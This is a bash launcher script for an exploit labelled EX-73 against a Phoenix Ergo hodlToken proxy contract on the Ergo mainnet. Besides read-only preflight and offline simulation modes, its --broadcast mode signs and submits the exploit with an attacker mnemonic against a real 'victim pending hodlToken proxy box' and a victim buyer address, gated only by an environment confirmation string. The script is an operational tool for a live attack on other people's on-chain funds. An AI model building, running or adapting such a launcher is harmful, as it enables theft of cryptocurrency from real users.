#!/usr/bin/env bash
# EX-73 Phoenix Ergo hodlToken proxy — guarded wrapper. Default is read-only DRY-RUN.
# No transaction is signed or sent unless --broadcast AND CONFIRM_BROADCAST=YES_EX73.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
while [ $# -gt 0 ]; do
  case "$1" in
    --dry-run) MODE="dry-run" ;;
    --simulate) MODE="simulate" ;;
    --negative) MODE="negative" ;;
    --broadcast) MODE="broadcast" ;;
    --help|-h)
      cat <<'USAGE'
Usage: ./run.sh [--dry-run | --simulate | --negative | --broadcast]
  --dry-run    (default) live read-only Ergo preflight; aborts when 0 pending proxy boxes.
  --simulate   offline fixture proof-signing of exact deployed ErgoTrees (needs ATTACKER_MNEMONIC env).
  --negative   offline independent negative controls (needs ATTACKER_MNEMONIC env).
  --broadcast  live build/sign/submit of the exploit for a real pending proxy box; requires
               ATTACKER_MNEMONIC, ERGO_NODE_URL, BANK_BOX_ID, PENDING_BOX_ID, BUYER_ADDRESS,
               and CONFIRM_BROADCAST=YES_EX73. Never put keys/mnemonics in files.
Env (names only): ERGO_API_URL (default public explorer), ERGO_NODE_URL, ERGO_EXPLORER_URL,
                 ERGO_NODE_API_KEY (optional), ATTACKER_MNEMONIC, BANK_BOX_ID, PENDING_BOX_ID,
                 BUYER_ADDRESS, CONFIRM_BROADCAST, SBT_BIN.
No private mempool exists on Ergo; see README.md for mitigation.
USAGE
      exit 0 ;;
    *) echo "ABORT: unknown argument $1" >&2; exit 2 ;;
  esac
  shift
done

if [ "$MODE" = "dry-run" ]; then
  # Verify Ergo mainnet state and the exact bank box; abort if gate absent.
  python3 preflight_live.py --preflight
  exit $?
fi

if [ "$MODE" = "simulate" ] || [ "$MODE" = "negative" ] || [ "$MODE" = "broadcast" ]; then
  : "${ATTACKER_MNEMONIC:?ABORT: export ATTACKER_MNEMONIC in your shell only (never in a file)}"
else
  echo "ABORT: bad mode $MODE" >&2; exit 2
fi

SBT_BIN="${SBT_BIN:-sbt}"
if ! command -v "$SBT_BIN" >/dev/null 2>&1 && [ ! -x "$SBT_BIN" ]; then
  echo "ABORT: sbt not found (install sbt 1.9+ or set SBT_BIN=/path/to/sbt)" >&2
  exit 1
fi

if [ "$MODE" = "simulate" ]; then
  echo "DRY-RUN FIXTURE SIMULATION: exact deployed ErgoTrees, no broadcast"
  cd ergo_poc
  exec "$SBT_BIN" -batch "runMain Ex73Exploit simulate"
fi

if [ "$MODE" = "negative" ]; then
  echo "OFFLINE NEGATIVE CONTROLS: tampered/unsigned spends must be rejected; no broadcast"
  cd ergo_poc
  exec "$SBT_BIN" -batch "runMain Ex73Exploit negative"
fi

# ---- broadcast mode: hard gates ----
if [ "${CONFIRM_BROADCAST:-}" != "YES_EX73" ]; then
  echo "ABORT: --broadcast requires CONFIRM_BROADCAST=YES_EX73" >&2
  exit 1
fi
: "${ERGO_NODE_URL:?ABORT: export ERGO_NODE_URL (your Ergo node REST URL; no keys in files)}"
: "${BANK_BOX_ID:?ABORT: export BANK_BOX_ID (current unspent hodlCOMET10 bank box)}"
: "${PENDING_BOX_ID:?ABORT: export PENDING_BOX_ID (victim pending hodlToken proxy box)}"
: "${BUYER_ADDRESS:?ABORT: export BUYER_ADDRESS (victim P2PK address from pending box R4)}"

# Re-run live preflight (exits 2 if no pending proxy box / bank changed) before signing.
python3 preflight_live.py --preflight

echo "BROADCAST ENABLED: Ergo mainnet, bank=$BANK_BOX_ID pending=$PENDING_BOX_ID; submitting via ERGO_NODE_URL"
cd ergo_poc
exec "$SBT_BIN" -batch "runMain Ex73Exploit live --broadcast"
